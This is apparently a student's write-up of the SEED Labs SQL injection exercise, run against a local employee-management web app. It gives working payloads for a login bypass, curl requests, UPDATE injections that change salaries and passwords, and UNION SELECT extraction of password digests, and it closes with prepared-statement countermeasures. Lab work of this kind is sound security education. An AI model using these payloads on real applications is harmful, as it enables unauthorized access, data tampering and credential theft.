# Lab's Aim

Complete operations on a fictitious organization's internal web app about employee management, without knowing the usernames and passwords of the users involved.

# SEED-LAB

SEED-Lab guided-execution part, focused on authentication bypass.

## Task 1: Preliminary information

Demonstration of communication with the database. Through the Docker terminal, I communicate with the MySQL server and, by logging in as `root` (password `dees`), I am able to obtain all the information I consider relevant. For example, Alice's account details:

![Alice's information](images/alice.png)

## Task 2: Login with another account

The goal of this task is to log in using another user's account without knowing their credentials, especially their password.

> Note: it is assumed that the usernames of the accounts are known.

### Task 2.1: Admin login using Web-App

Based on how the PHP backend code is structured:

```PHP
$input_uname = $_GET[’username’];
$input_pwd = $_GET[’Password’];
$hashed_pwd = sha1($input_pwd);
...
$sql = "SELECT id, name, eid, salary, birth, ssn, address, email, nickname, Password FROM credential
WHERE name= ’$input_uname’ and Password=’$hashed_pwd’";
$result = $conn -> query($sql);
// The following is Pseudo Code
if(id != NULL) {
    if(name==’admin’) {
        return All employees information;
    } else if (name !=NULL){
        return employee information;
    }
} else {
    Authentication Fails;
}
```

Note: the backend code checks the username first, so that alone is enough to pass the checks.  

Thus, in the Web-App I enter `Username=`

```SQL
admin' -- 
```

Because everything else is then ignored, since it is commented out using `-- `.

After submitting the form, I obtain the information of all the users in the system:

![Admin table](images/admin_table.png)

### Task 2.2: Admin login using `curl`

Now I have to do the same thing as in paragraph [2.1](#task-21-admin-login-using-web-app), but using the command-line program `curl`.

Therefore, by writing:

```Bash
curl 'http://www.seed-server.com:8080/unsafe_home.php?username=admin%27--+&Password='
```

> Note: to fully understand the command, it is necessary to mention that I mapped the web service to port 8080.

I obtain exactly the same web page that, when rendered, would produce the same result seen in the previous paragraph:

```HTML
<!--
SEED Lab: SQL Injection Education Web plateform
Author: Kailiang Ying
Email: kying@syr.edu
-->

<!--
SEED Lab: SQL Injection Education Web plateform
Enhancement Version 1
Date: 12th April 2018
Developer: Kuber Kohli

Update: Implemented the new bootsrap design. Implemented a new Navbar at the top with two menu options for Home and edit profile, with a button to
logout. The profile details fetched will be displayed using the table class of bootstrap with a dark table head theme.

NOTE: please note that the navbar items should appear only for users and the page with error login message should not have any of these items at
all. Therefore the navbar tag starts before the php tag but it end within the php script adding items as required.
-->

<!DOCTYPE html>
<html lang="en">
<head>
  <!-- Required meta tags -->
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">

  <!-- Bootstrap CSS -->
  <link rel="stylesheet" href="css/bootstrap.min.css">
  <link href="css/style_home.css" type="text/css" rel="stylesheet">

  <!-- Browser Tab title -->
  <title>SQLi Lab</title>
</head>
<body>
  <nav class="navbar fixed-top navbar-expand-lg navbar-light" style="background-color: #3EA055;">
    <div class="collapse navbar-collapse" id="navbarTogglerDemo01">
      <a class="navbar-brand" href="unsafe_home.php" ><img src="seed_logo.png" style="height: 40px; width: 200px;" alt="SEEDLabs"></a>

      <ul class='navbar-nav mr-auto mt-2 mt-lg-0' style='padding-left: 30px;'><li class='nav-item active'><a class='nav-link' href='unsafe_home.php'>Home <span class='sr-only'>(current)</span></a></li><li class='nav-item'><a class='nav-link' href='unsafe_edit_frontend.php'>Edit Profile</a></li></ul><button onclick='logout()' type='button' id='logoffBtn' class='nav-link my-2 my-lg-0'>Logout</button></div></nav><div class='container'><br><h1 class='text-center'><b> User Details </b></h1><hr><br><table class='table table-striped table-bordered'><thead class='thead-dark'><tr><th scope='col'>Username</th><th scope='col'>EId</th><th scope='col'>Salary</th><th scope='col'>Birthday</th><th scope='col'>SSN</th><th scope='col'>Nickname</th><th scope='col'>Email</th><th scope='col'>Address</th><th scope='col'>Ph. Number</th></tr></thead><tbody><tr><th scope='row'> Alice</th><td>10000</td><td>20000</td><td>9/20</td><td>10211002</td><td></td><td></td><td></td><td></td></tr><tr><th scope='row'> Boby</th><td>20000</td><td>30000</td><td>4/20</td><td>10213352</td><td></td><td></td><td></td><td></td></tr><tr><th scope='row'> Ryan</th><td>30000</td><td>50000</td><td>4/10</td><td>98993524</td><td></td><td></td><td></td><td></td></tr><tr><th scope='row'> Samy</th><td>40000</td><td>90000</td><td>1/11</td><td>32193525</td><td></td><td></td><td></td><td></td></tr><tr><th scope='row'> Ted</th><td>50000</td><td>110000</td><td>11/3</td><td>32111111</td><td></td><td></td><td></td><td></td></tr><tr><th scope='row'> Admin</th><td>99999</td><td>400000</td><td>3/5</td><td>43254314</td><td></td><td></td><td></td><td></td></tr></tbody></table>      <br><br>
      <div class="text-center">
        <p>
          Copyright &copy; SEED LABs
        </p>
      </div>
    </div>
    <script type="text/javascript">
    function logout(){
      location.href = "logoff.php";
    }
    </script>
  </body>
  </html>
```

### Task 2.3: Piggybacked query

The `mysqli::query()` method executes only one SQL statement per call. Therefore, it prevents the execution of multiple statements through the same query string, unlike `mysqli::multi_query()`. As it is possible to see with:  

```Bash
curl 'http://www.seed-server.com:8080/unsafe_home.php?username=admin%27%3BSELECT+1%3B--+&Password='
```

The harmless query `SELECT 1;`, used purely as a "probe" immediately after entering the username, does not produce any result other than an error:

![Stacked query error](images/stacked_query.png)  

However, this method is not a general protection against SQL injection, since an attacker can still modify the original SQL statement, for example by using a UNION SELECT.

## Task 3: `UPDATE` statement injection

So far, the SQLi attacks have targeted component C of the CIA Triad: *Confidentiality*, since I have only obtained information that I should not have been able to access.

The next step is to affect pillar I: *Integrity*. In fact, I will try to modify the data stored in the database without the consent of the users involved.

### Task 3.1: Alice's salary increment

The PHP backend code used to modify personal profile information is the following:

```PHP
$hashed_pwd = sha1($input_pwd);
$sql = "UPDATE credential SET
nickname=’$input_nickname’,
email=’$input_email’,
address=’$input_address’,
Password=’$hashed_pwd’,
PhoneNumber=’$input_phonenumber’
WHERE ID=$id;";
$conn->query($sql);
```

> Note: a user must be logged in to access the profile information editing page, so I need to log in as Alice by performing SQLi during the login process, as seen in [2.1](#task-21-admin-login-using-web-app): `alice';-- `

Note: it is assumed that we know that salary information is stored in a column called "salary".

Therefore, in the first field available for modifying account information ("nickname"), I enter my query, modifying the verification condition in the database (`WHERE` clause):

```SQL
alice', salary='12345' WHERE name='alice';-- 
```

![Alice's salary modification](images/alice_salary.png)

### Task 3.2: Boss' salary decrement

If Alice now wanted to modify her boss Boby's salary, she could simply do so through the injection:

```SQL
', salary='1' WHERE name='boby';-- 
```

Note: the modification made by Alice in this case would be silent and invisible to her unless she used the SQLi seen in [2.1](#task-21-admin-login-using-web-app) to log in as Admin and view everyone's data, as shown in the following image:

![Admin salary view](images/admin_salary_view.png)

### Task 3.3: Boss' password change

If Alice now also wanted to change her boss's password without him knowing, she would need to exploit her knowledge of the backend's internal logic. In fact, knowing that the web app internally works with the password digest (SHA1) of users rather than the password itself, she can:

1. Generate the digest of the boss's new password using any terminal:

    ```Bash
    printf '%s' 'Ihatemyboss' | sha1sum
    ```

2. Write the SQLi using this digest instead of the plaintext password in the account information modification operation, as seen in [3.2](#task-32-boss-salary-decrement) (in the first available field, "nickname"):

    ```SQL
    ', Password='1b2d0afbc5b0eb26c5276d1070b2d187b65c5fcd' WHERE name='boby';-- 
    ```

Indeed, from the MySQL server control panel (logging in as root, using the same procedure seen in [1](#task-1-preliminary-information)), the password change can be seen:

![MySQL control panel: boss' password change](images/mysql_root_salary_view.png)  

Furthermore, in the section [4](#task-4-countermeasures) Alice is using Boby's new password to enter in his account.  

## Task 4: Countermeasures

*Prepared statements* are used as a countermeasure against these attacks. They are precompiled queries into which user data is inserted through placeholders. In this way, the query compilation phase has already been completed, and user data cannot be interpreted as a query by the system.

I, therefore, focused on the page provided by the authors, `http://www.seed-server.com:8080/defense/`, in order to modify the `unsafe.php` file and make the user's login secure against SQLi.

I modified this code:

```PHP
$result = $conn->query("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name= '$input_uname' and Password= '$hashed_pwd'");
```

to write the *prepared statement* that protects the system against the "malicious" login seen in paragraph [2.1](#task-21-admin-login-using-web-app):

```PHP
$stmt = $conn->prepare("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name = ? AND Password = ?");
$stmt->bind_param("ss", $input_uname, $hashed_pwd);
$stmt->execute();
$result = $stmt->get_result();
```

_Happy path_ - By entering the credentials modified by Alice for her boss Boby in paragraph [3.3](#task-33-boss-password-change), we correctly obtain his account information:

![Boby account info](images/boby_info.png)

After the modification, the *happy path* continues to work as expected. However, if I try to execute the SQLi from paragraph [2.1](#task-21-admin-login-using-web-app), the `unsafe.php` program (corrected with the prepared statement) does not find any match between the entered data and the data in the internal database, and therefore does not return any information:

![Attempt SQLi after prepared statement](images/defended.png)

# Personal contribution

I continue with my personal contribution to the SEED-Lab by performing a data extraction operation.

I perform a user login test using a `UNION SELECT`:

```SQL
utente_inesistente' UNION SELECT 0, 'Probe', 0, 12345, '2000-01-01', '00000000', '0000000000', 'Test Address', 'test@example.invalid', 'Demo', 'test';-- 
```

Note: the query used works only if the output of the first query has the same number of columns as the second query, and compatible data types for each column. For this reason, 11 fields were defined in the test query.

The result is encouraging:

![UNION SELECT probe](images/union_select_probe.png)

This means that the login `SELECT` query can be used to append a `UNION` to it (and print constants defined by me for testing purposes in the query), but this does not yet mean that this technique can be exploited to extract sensitive data from the *credential* table.

Further tests confirmed that it is possible to extract sensitive database information, such as the version of the DBMS being used, through the `VERSION()` function. In fact, if inserted into the *salary* column, it is actually executed and returns the version of the MySQL DBMS being used: 8.0.22. The same result is obtained with the `USER()`, `CURRENT_USER()` and `DATABASE()` functions.

To demonstrate the real impact of this technique, I want to show that it is possible to extract the password digests of accounts, for example filtering by username. If the attacker knew every username, they could extract all users' password digests through this query (referring to Boby, for example):

```SQL
' UNION 
SELECT 0, 'Pwd of Boby:', 0, 0, '0000-00-00', '0', '0', password, 'pwd@boby', '', '' 
    FROM credential
    WHERE name='boby';-- 
```

![Boby's password via UNION](images/boby_pswd.png)

> Note: I chose to insert data into the query to make the image easier to read, but they are not necessary. One fundamental point, however, is to return the password in a column whose data type is compatible with the actual password data type (for example, it would not have worked if I had returned *password* in the fourth column — the salary column — since it is numeric).

## Final considerations

Based on the same initial assumptions and conditions, it is possible to extract the password digests of all users, one by one (including Admin!).

After interacting with the database through SQLi, an attacker can perform offline password-cracking attacks against the extracted digests, potentially recovering the plaintext passwords of the users.

This is possible because the application uses SHA-1 to store passwords, that is a fast hashing algorithm and not suitable for password storage. Furthermore, the application does not use a salt, which makes the hashes vulnerable to precomputed lookup tables and rainbow tables.

An attacker can use tools such as Hashcat to perform dictionary or brute-force attacks against the extracted hashes. If successful, the attacker can recover the original passwords and impersonate the corresponding users without their knowledge.

This demonstrates that the impact of the SQL injection vulnerability is not limited to the disclosure of personal information: it can also lead to account compromise and unauthorized access to the application.

## Root Causes & Takeaways

**Root causes**
* Direct insertion of user input into SQL queries (`SELECT` and `UPDATE`) without validation or separation between code and data.
* Lack of *prepared statements* and parameterization on vulnerable endpoints, which makes it possible to alter the query (authentication bypass, `UNION SELECT` and record modification).
* Weak hashing without *salt* (SHA-1), which reduces the cost of offline cracking once the digests have been extracted.
* Exposure of detailed SQL errors to the client, which is useful during the attacker's *recon* phase to reconstruct the query syntax and constraints.

**Takeaways**
* Apply *prepared statements* wherever possible (including secondary flows) and verify the scope of the defenses.
* Minimize the information returned to the user in case of an error (avoiding the exposure of sensitive columns or raw error messages).
* Improve secret management by using *salted* hashing functions and always enforce explicit authorization checks on the server side.